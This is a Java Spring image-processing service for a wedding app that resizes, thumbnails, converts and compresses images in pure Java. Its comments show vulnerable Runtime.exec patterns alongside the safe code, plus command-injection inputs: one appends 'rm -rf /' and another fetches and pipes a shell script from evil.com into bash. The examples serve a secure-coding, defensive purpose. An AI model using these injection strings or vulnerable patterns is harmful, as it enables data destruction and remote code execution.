package com.goatweddings.modules.report.service;

import com.goatweddings.common.exception.BadRequestException;
import lombok.extern.slf4j.Slf4j;
import org.springframework.stereotype.Service;
import org.springframework.web.multipart.MultipartFile;

import javax.imageio.ImageIO;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.util.Set;

/**
 * Service for image processing operations using pure Java libraries.
 *
 * <h3>COMMAND INJECTION PREVENTION (OWASP A03:2021)</h3>
 * <p>This service uses <b>Java ImageIO and AWT Graphics2D</b> for all image operations.
 * No external CLI tools are ever invoked, completely eliminating command injection risk.</p>
 *
 * <table border="1">
 *   <tr><th>Operation</th><th>Safe (Java Library)</th><th>Vulnerable (CLI) — NEVER USE</th></tr>
 *   <tr>
 *     <td>Resize</td>
 *     <td>{@code Graphics2D.drawImage()}</td>
 *     <td>{@code Runtime.exec("convert " + input + " -resize 800x600 " + output)}</td>
 *   </tr>
 *   <tr>
 *     <td>Convert format</td>
 *     <td>{@code ImageIO.write(image, "png", output)}</td>
 *     <td>{@code Runtime.exec("convert " + input + " " + output + ".png")}</td>
 *   </tr>
 *   <tr>
 *     <td>Thumbnail</td>
 *     <td>{@code Graphics2D with RenderingHints}</td>
 *     <td>{@code Runtime.exec("ffmpeg -i " + input + " -vf scale=150:-1 " + output)}</td>
 *   </tr>
 *   <tr>
 *     <td>Compress</td>
 *     <td>{@code ImageIO.write() with ImageWriteParam}</td>
 *     <td>{@code Runtime.exec("jpegoptim --size=" + size + " " + filename)}</td>
 *   </tr>
 * </table>
 *
 * <pre>
 * // ===== VULNERABLE — NEVER DO THIS =====
 * String cmd = "convert " + userFilename + " -resize " + userSize + " output.jpg";
 * Runtime.getRuntime().exec(cmd);
 * // Attacker input: "image.jpg; rm -rf / #" → executes arbitrary command!
 *
 * // ===== SAFE — What this service does =====
 * byte[] resized = imageService.resizeImage(file, 800, 600);
 * // No shell involved, no injection possible
 * </pre>
 *
 * @see javax.imageio.ImageIO
 * @see java.awt.Graphics2D
 */
@Service
@Slf4j
public class ImageService {

    /**
     * Allowed image MIME types for upload.
     */
    private static final Set<String> ALLOWED_MIME_TYPES = Set.of(
            "image/jpeg", "image/png", "image/gif", "image/bmp", "image/webp"
    );

    /**
     * Allowed output format names for ImageIO.write().
     */
    private static final Set<String> ALLOWED_OUTPUT_FORMATS = Set.of(
            "jpg", "jpeg", "png", "gif", "bmp"
    );

    /**
     * Maximum allowed dimension (width or height) in pixels.
     */
    private static final int MAX_DIMENSION = 4096;

    /**
     * Default thumbnail size in pixels.
     */
    private static final int DEFAULT_THUMBNAIL_SIZE = 150;

    // ==================== Resize Image ====================

    /**
     * Resizes an image to the specified dimensions using Java Graphics2D.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Uses {@link Graphics2D#drawImage} for resizing.
     * No external process (ImageMagick, GraphicsMagick, ffmpeg) is invoked.
     * Width and height are validated as integers — never interpolated into a command string.</p>
     *
     * <pre>
     * // SAFE — This method:
     * BufferedImage resized = new BufferedImage(width, height, TYPE_INT_RGB);
     * Graphics2D g = resized.createGraphics();
     * g.drawImage(original, 0, 0, width, height, null);
     *
     * // VULNERABLE — Never do this:
     * Runtime.getRuntime().exec("convert " + inputFile + " -resize " + width + "x" + height + " " + outputFile);
     * </pre>
     *
     * @param file   the uploaded image file
     * @param width  target width in pixels (1–4096)
     * @param height target height in pixels (1–4096)
     * @return resized image as JPEG byte array
     * @throws BadRequestException if file is invalid or dimensions are out of range
     */
    public byte[] resizeImage(MultipartFile file, int width, int height) {
        validateImageFile(file);
        validateDimensions(width, height);

        try {
            BufferedImage originalImage = readImage(file.getInputStream());

            // SAFE: Pure Java resizing — no shell commands
            BufferedImage resizedImage = new BufferedImage(width, height, BufferedImage.TYPE_INT_RGB);
            Graphics2D g2d = resizedImage.createGraphics();
            try {
                applyHighQualityRenderingHints(g2d);
                g2d.drawImage(originalImage, 0, 0, width, height, null);
            } finally {
                g2d.dispose();
            }

            log.debug("Resized image from {}x{} to {}x{}",
                    originalImage.getWidth(), originalImage.getHeight(), width, height);

            return writeImageToBytes(resizedImage, "jpg");

        } catch (IOException e) {
            log.error("Failed to resize image: {}", e.getMessage());
            throw new BadRequestException("Không thể xử lý hình ảnh");
        }
    }

    /**
     * Resizes an image maintaining the original aspect ratio.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Calculates target dimensions in Java
     * and uses Graphics2D for rendering. No CLI tools involved.</p>
     *
     * @param file     the uploaded image file
     * @param maxWidth maximum target width in pixels (1–4096)
     * @return resized image as JPEG byte array, maintaining aspect ratio
     * @throws BadRequestException if file is invalid or maxWidth is out of range
     */
    public byte[] resizeImageKeepAspectRatio(MultipartFile file, int maxWidth) {
        validateImageFile(file);
        if (maxWidth < 1 || maxWidth > MAX_DIMENSION) {
            throw new BadRequestException("Chiều rộng phải từ 1 đến " + MAX_DIMENSION + " pixels");
        }

        try {
            BufferedImage originalImage = readImage(file.getInputStream());

            int originalWidth = originalImage.getWidth();
            int originalHeight = originalImage.getHeight();

            // Calculate proportional height
            if (originalWidth <= maxWidth) {
                // Image is already smaller — return as-is in JPEG
                return writeImageToBytes(originalImage, "jpg");
            }

            double ratio = (double) maxWidth / originalWidth;
            int targetHeight = (int) Math.round(originalHeight * ratio);

            // SAFE: Pure Java calculation + Graphics2D rendering
            BufferedImage resizedImage = new BufferedImage(maxWidth, targetHeight, BufferedImage.TYPE_INT_RGB);
            Graphics2D g2d = resizedImage.createGraphics();
            try {
                applyHighQualityRenderingHints(g2d);
                g2d.drawImage(originalImage, 0, 0, maxWidth, targetHeight, null);
            } finally {
                g2d.dispose();
            }

            log.debug("Resized image (aspect ratio) from {}x{} to {}x{}",
                    originalWidth, originalHeight, maxWidth, targetHeight);

            return writeImageToBytes(resizedImage, "jpg");

        } catch (IOException e) {
            log.error("Failed to resize image: {}", e.getMessage());
            throw new BadRequestException("Không thể xử lý hình ảnh");
        }
    }

    // ==================== Create Thumbnail ====================

    /**
     * Creates a square thumbnail from an image using Java Graphics2D.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Uses pure Java image processing.
     * Crops to center square, then scales down — no external tools.</p>
     *
     * <pre>
     * // SAFE — This method:
     * BufferedImage cropped = original.getSubimage(x, y, size, size);
     * Graphics2D g = thumbnail.createGraphics();
     * g.drawImage(cropped, 0, 0, thumbSize, thumbSize, null);
     *
     * // VULNERABLE — Never do this:
     * Runtime.getRuntime().exec("convert " + inputFile + " -thumbnail 150x150^ " + outputFile);
     * </pre>
     *
     * @param file      the uploaded image file
     * @param thumbSize thumbnail size in pixels (square), default 150
     * @return square thumbnail as JPEG byte array
     * @throws BadRequestException if file is invalid
     */
    public byte[] createThumbnail(MultipartFile file, int thumbSize) {
        validateImageFile(file);
        if (thumbSize < 1 || thumbSize > MAX_DIMENSION) {
            thumbSize = DEFAULT_THUMBNAIL_SIZE;
        }

        try {
            BufferedImage originalImage = readImage(file.getInputStream());

            // Crop to center square
            int originalWidth = originalImage.getWidth();
            int originalHeight = originalImage.getHeight();
            int cropSize = Math.min(originalWidth, originalHeight);
            int cropX = (originalWidth - cropSize) / 2;
            int cropY = (originalHeight - cropSize) / 2;

            BufferedImage croppedImage = originalImage.getSubimage(cropX, cropY, cropSize, cropSize);

            // SAFE: Scale using Graphics2D — no external process
            BufferedImage thumbnail = new BufferedImage(thumbSize, thumbSize, BufferedImage.TYPE_INT_RGB);
            Graphics2D g2d = thumbnail.createGraphics();
            try {
                applyHighQualityRenderingHints(g2d);
                g2d.drawImage(croppedImage, 0, 0, thumbSize, thumbSize, null);
            } finally {
                g2d.dispose();
            }

            log.debug("Created {}x{} thumbnail from {}x{} image",
                    thumbSize, thumbSize, originalWidth, originalHeight);

            return writeImageToBytes(thumbnail, "jpg");

        } catch (IOException e) {
            log.error("Failed to create thumbnail: {}", e.getMessage());
            throw new BadRequestException("Không thể tạo thumbnail");
        }
    }

    /**
     * Creates a thumbnail with default size (150x150).
     *
     * @param file the uploaded image file
     * @return square thumbnail as JPEG byte array
     */
    public byte[] createThumbnail(MultipartFile file) {
        return createThumbnail(file, DEFAULT_THUMBNAIL_SIZE);
    }

    // ==================== Convert Format ====================

    /**
     * Converts an image to a different format using Java ImageIO.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Uses {@link ImageIO#write} for format conversion.
     * The target format is validated against a whitelist of allowed formats.
     * No external converter (ImageMagick, ffmpeg, etc.) is called.</p>
     *
     * <pre>
     * // SAFE — This method:
     * ImageIO.write(image, "png", outputStream);  // format from whitelist
     *
     * // VULNERABLE — Never do this:
     * Runtime.getRuntime().exec("convert " + inputPath + " " + outputPath + "." + userFormat);
     * // Attacker input for format: "png; curl evil.com/shell.sh | bash #"
     * </pre>
     *
     * @param file         the uploaded image file
     * @param targetFormat the target format (jpg, png, gif, bmp)
     * @return converted image as byte array in the target format
     * @throws BadRequestException if file or target format is invalid
     */
    public byte[] convertFormat(MultipartFile file, String targetFormat) {
        validateImageFile(file);

        // Whitelist validation — only allow known safe format strings
        String normalizedFormat = targetFormat.toLowerCase().trim();
        if (!ALLOWED_OUTPUT_FORMATS.contains(normalizedFormat)) {
            throw new BadRequestException(
                    "Định dạng không hỗ trợ: " + normalizedFormat +
                    ". Chỉ hỗ trợ: " + ALLOWED_OUTPUT_FORMATS);
        }

        try {
            BufferedImage originalImage = readImage(file.getInputStream());

            // For JPEG output, convert ARGB to RGB (JPEG doesn't support alpha)
            if ("jpg".equals(normalizedFormat) || "jpeg".equals(normalizedFormat)) {
                originalImage = removeAlphaChannel(originalImage);
            }

            // SAFE: ImageIO.write with validated format string — no shell command
            byte[] result = writeImageToBytes(originalImage, normalizedFormat);

            log.debug("Converted image to {} format, size: {} bytes", normalizedFormat, result.length);

            return result;

        } catch (IOException e) {
            log.error("Failed to convert image format: {}", e.getMessage());
            throw new BadRequestException("Không thể chuyển đổi định dạng hình ảnh");
        }
    }

    // ==================== Compress Image ====================

    /**
     * Compresses a JPEG image to reduce file size using Java ImageIO.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Uses {@link javax.imageio.ImageWriteParam}
     * to control compression quality. No external tool (jpegoptim, pngquant,
     * tinypng CLI) is invoked.</p>
     *
     * <pre>
     * // SAFE — This method:
     * ImageWriteParam param = writer.getDefaultWriteParam();
     * param.setCompressionMode(MODE_EXPLICIT);
     * param.setCompressionQuality(quality);  // float 0.0-1.0
     *
     * // VULNERABLE — Never do this:
     * Runtime.getRuntime().exec("jpegoptim --max=" + quality + " " + filename);
     * </pre>
     *
     * @param file    the uploaded image file
     * @param quality compression quality from 0.0 (max compression) to 1.0 (max quality)
     * @return compressed image as JPEG byte array
     * @throws BadRequestException if file is invalid or quality is out of range
     */
    public byte[] compressImage(MultipartFile file, float quality) {
        validateImageFile(file);

        if (quality < 0.0f || quality > 1.0f) {
            throw new BadRequestException("Chất lượng nén phải từ 0.0 đến 1.0");
        }

        try {
            BufferedImage originalImage = readImage(file.getInputStream());
            originalImage = removeAlphaChannel(originalImage);

            // SAFE: Use ImageIO writer with compression parameter — no CLI
            ByteArrayOutputStream baos = new ByteArrayOutputStream();

            var jpegWriter = ImageIO.getImageWritersByFormatName("jpg").next();
            var writeParam = jpegWriter.getDefaultWriteParam();
            writeParam.setCompressionMode(javax.imageio.ImageWriteParam.MODE_EXPLICIT);
            writeParam.setCompressionQuality(quality);

            var imageOutputStream = ImageIO.createImageOutputStream(baos);
            try {
                jpegWriter.setOutput(imageOutputStream);
                jpegWriter.write(null,
                        new javax.imageio.IIOImage(originalImage, null, null),
                        writeParam);
            } finally {
                jpegWriter.dispose();
                imageOutputStream.close();
            }

            byte[] result = baos.toByteArray();
            log.debug("Compressed image with quality {}, size: {} bytes", quality, result.length);

            return result;

        } catch (IOException e) {
            log.error("Failed to compress image: {}", e.getMessage());
            throw new BadRequestException("Không thể nén hình ảnh");
        }
    }

    // ==================== Image Info ====================

    /**
     * Gets the dimensions of an uploaded image using Java ImageIO.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Uses {@link ImageIO#read} to decode the image
     * in-process. No external tool (identify, exiftool, ffprobe) is invoked.</p>
     *
     * @param file the uploaded image file
     * @return int array [width, height]
     * @throws BadRequestException if file is invalid or cannot be read
     */
    public int[] getImageDimensions(MultipartFile file) {
        validateImageFile(file);

        try {
            BufferedImage image = readImage(file.getInputStream());
            return new int[]{image.getWidth(), image.getHeight()};
        } catch (IOException e) {
            log.error("Failed to read image dimensions: {}", e.getMessage());
            throw new BadRequestException("Không thể đọc thông tin hình ảnh");
        }
    }

    /**
     * Reads image bytes (e.g. from database or storage) and resizes them.
     *
     * <p><b>COMMAND INJECTION SAFE:</b> Pure Java processing, no external tools.</p>
     *
     * @param imageBytes the raw image bytes
     * @param width      target width
     * @param height     target height
     * @return resized image as JPEG byte array
     * @throws BadRequestException if image bytes are invalid
     */
    public byte[] resizeImageBytes(byte[] imageBytes, int width, int height) {
        validateDimensions(width, height);

        try {
            BufferedImage originalImage = ImageIO.read(new ByteArrayInputStream(imageBytes));
            if (originalImage == null) {
                throw new BadRequestException("Dữ liệu hình ảnh không hợp lệ");
            }

            BufferedImage resizedImage = new BufferedImage(width, height, BufferedImage.TYPE_INT_RGB);
            Graphics2D g2d = resizedImage.createGraphics();
            try {
                applyHighQualityRenderingHints(g2d);
                g2d.drawImage(originalImage, 0, 0, width, height, null);
            } finally {
                g2d.dispose();
            }

            return writeImageToBytes(resizedImage, "jpg");

        } catch (IOException e) {
            log.error("Failed to resize image bytes: {}", e.getMessage());
            throw new BadRequestException("Không thể xử lý hình ảnh");
        }
    }

    // ==================== Validation Helpers ====================

    /**
     * Validates that the uploaded file is a supported image.
     *
     * @param file the uploaded file
     * @throws BadRequestException if file is null, empty, or not an allowed image type
     */
    private void validateImageFile(MultipartFile file) {
        if (file == null || file.isEmpty()) {
            throw new BadRequestException("File hình ảnh không được để trống");
        }

        String contentType = file.getContentType();
        if (contentType == null || !ALLOWED_MIME_TYPES.contains(contentType.toLowerCase())) {
            throw new BadRequestException(
                    "Loại file không hỗ trợ. Chỉ chấp nhận: JPEG, PNG, GIF, BMP, WebP");
        }
    }

    /**
     * Validates image dimensions are within acceptable range.
     *
     * @param width  target width
     * @param height target height
     * @throws BadRequestException if dimensions are out of range
     */
    private void validateDimensions(int width, int height) {
        if (width < 1 || width > MAX_DIMENSION || height < 1 || height > MAX_DIMENSION) {
            throw new BadRequestException(
                    "Kích thước phải từ 1 đến " + MAX_DIMENSION + " pixels");
        }
    }

    // ==================== Internal Helpers ====================

    /**
     * Reads an image from an InputStream using Java ImageIO.
     * SAFE: No external decoder process — ImageIO handles decoding in-process.
     */
    private BufferedImage readImage(InputStream inputStream) throws IOException {
        BufferedImage image = ImageIO.read(inputStream);
        if (image == null) {
            throw new BadRequestException("Không thể đọc file hình ảnh. File có thể bị hỏng");
        }
        return image;
    }

    /**
     * Writes a BufferedImage to byte array in the specified format.
     * SAFE: ImageIO.write() runs entirely in-process — no shell command.
     */
    private byte[] writeImageToBytes(BufferedImage image, String format) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        boolean written = ImageIO.write(image, format, baos);
        if (!written) {
            throw new IOException("ImageIO writer not found for format: " + format);
        }
        return baos.toByteArray();
    }

    /**
     * Removes alpha channel by painting the image on a white RGB background.
     * Required for formats that don't support transparency (JPEG).
     */
    private BufferedImage removeAlphaChannel(BufferedImage image) {
        if (image.getType() == BufferedImage.TYPE_INT_RGB) {
            return image; // Already RGB, no alpha
        }

        BufferedImage rgbImage = new BufferedImage(
                image.getWidth(), image.getHeight(), BufferedImage.TYPE_INT_RGB);
        Graphics2D g2d = rgbImage.createGraphics();
        try {
            g2d.setColor(Color.WHITE);
            g2d.fillRect(0, 0, image.getWidth(), image.getHeight());
            g2d.drawImage(image, 0, 0, null);
        } finally {
            g2d.dispose();
        }
        return rgbImage;
    }

    /**
     * Applies high-quality rendering hints to Graphics2D for better image scaling.
     * SAFE: Pure Java rendering configuration — no external process.
     */
    private void applyHighQualityRenderingHints(Graphics2D g2d) {
        g2d.setRenderingHint(RenderingHints.KEY_INTERPOLATION,
                RenderingHints.VALUE_INTERPOLATION_BICUBIC);
        g2d.setRenderingHint(RenderingHints.KEY_RENDERING,
                RenderingHints.VALUE_RENDER_QUALITY);
        g2d.setRenderingHint(RenderingHints.KEY_ANTIALIASING,
                RenderingHints.VALUE_ANTIALIAS_ON);
        g2d.setRenderingHint(RenderingHints.KEY_COLOR_RENDERING,
                RenderingHints.VALUE_COLOR_RENDER_QUALITY);
    }
}
